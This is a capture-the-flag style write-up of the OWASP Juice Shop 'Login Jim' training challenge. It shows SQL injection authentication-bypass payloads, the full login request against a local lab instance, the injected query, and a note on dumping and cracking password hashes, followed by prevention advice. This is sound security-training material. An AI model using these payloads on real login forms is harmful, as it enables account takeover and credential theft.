# OWASP Juice Shop - Login Jim (SQL Injection)

**Challenge:** Login Jim  
**Difficulty:** ★★☆☆☆  
**Category:** Injection  
**Date Completed:** 10 December 2026  
**Status:** Solved

---

## Goal of the Challenge

Log in to the application using the user account of **Jim** (`jim@juice-sh.op`).

---

## Discovered Vulnerability

**SQL Injection** in the login form (`POST /rest/user/login`) + previously extracted credentials via UNION SQLi on the search endpoint.

Two possible paths:

1. Classic authentication bypass (`' OR 1=1--`) — returns the first user (usually admin).
2. Targeted login using Jim’s email + a bypass payload, or using the password hash obtained from the previous challenge.

In this case the successful payload used was:

```json
{
  "email": "jim@juice-sh.op'--",
  "password": "anything"
}
```

---

## HTTP Request Analysis

```http
POST /rest/user/login HTTP/1.1
Host: localhost:3000
Content-Type: application/json

{
  "email": "jim@juice-sh.op'--",
  "password": "dsadsadasdd"
}
```

**Result:** HTTP 200 + JWT for user Jim.

---

## Explanation of the SQL Query

Original query (simplified):

```sql
SELECT * FROM Users 
WHERE email = '<input>' AND password = '<password>'
```

After injection:

```sql
SELECT * FROM Users 
WHERE email = 'jim@juice-sh.op'--' AND password = 'dsadsadasdd'
```

- `'` closes the string
- `--` comments out the password check
- The query returns the row for `jim@juice-sh.op`

Alternative (from previous challenge): dump the password hash of Jim via UNION SELECT and try to crack it, or use it if the application compares hashes incorrectly.

---

## Result of Exploitation

- Successfully logged in as `jim@juice-sh.op`
- Challenge **Login Jim** marked as solved
- Account menu shows Jim’s email

---

## Screenshots

### Jim logged in

![Jim logged in](01-jim-logged-in.png)

### Login request with SQLi payload

![Login request](02-login-request.png)

---

## Prevention Methods

1. **Parameterized queries** (most important).
2. Never trust client-side input for authentication decisions.
3. Use strong password hashing (bcrypt/argon2) + proper comparison.
4. Generic error messages (“Invalid email or password”).
5. Rate limiting / account lockout on failed logins.
6. Multi-factor authentication for sensitive accounts.

---

## Key Takeaways

- Once you can extract data via SQLi (previous challenge), targeted account takeover becomes easy.
- Comment-based authentication bypass (`'--`) is still effective when input is concatenated.
- Always combine schema extraction + credential dumping + login bypass when testing.

---

## References

- [OWASP Juice Shop – Login Jim](https://pwning.owasp-juice.shop/companion-guide/latest/part2/injection.html)
- [OWASP – SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
